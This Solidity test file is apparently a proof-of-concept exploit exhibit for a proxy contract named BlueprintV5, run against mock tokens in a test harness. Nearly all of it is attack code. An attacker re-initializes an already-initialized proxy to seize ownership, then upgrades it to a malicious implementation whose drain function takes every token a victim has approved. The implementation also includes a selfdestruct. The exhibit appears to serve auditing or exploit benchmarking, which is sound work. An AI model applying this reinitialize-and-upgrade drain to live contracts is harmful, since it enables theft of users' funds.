// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IERC20Minimal_9014_L08_r1 {
    function transferFrom(address, address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

contract MaliciousImpl_9014_L08_r1 {
    function drain(address token, address victim, address to) external {
        IERC20Minimal_9014_L08_r1(token).transferFrom(victim, to, IERC20Minimal_9014_L08_r1(token).balanceOf(victim));
    }
    function destroy() external {
        selfdestruct(payable(msg.sender));
    }
}

contract Exploit_9014_L08_r1 is ExhibitHarness {
    address constant victim = address(0xBEEF);
    address constant attacker = address(0xBAD);

    function _setupApprovals() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupApprovals();

        // Attacker attempts to reinitialize the already-initialized proxy
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSelector(BlueprintV5.initialize.selector));
        assertTrue(ok, "reinitialize failed");

        // If reinitialization succeeded, attacker is owner and can upgrade
        assertEq(blueprint.owner(), attacker, "attacker not owner");

        MaliciousImpl_9014_L08_r1 malicious = new MaliciousImpl_9014_L08_r1();
        bytes memory drainData = abi.encodeWithSelector(
            MaliciousImpl_9014_L08_r1.drain.selector, address(mockToken), victim, attacker
        );
        vm.prank(attacker);
        blueprint.upgradeToAndCall(address(malicious), drainData);

        assertGt(mockToken.balanceOf(attacker), 0, "no drain");
    }
}
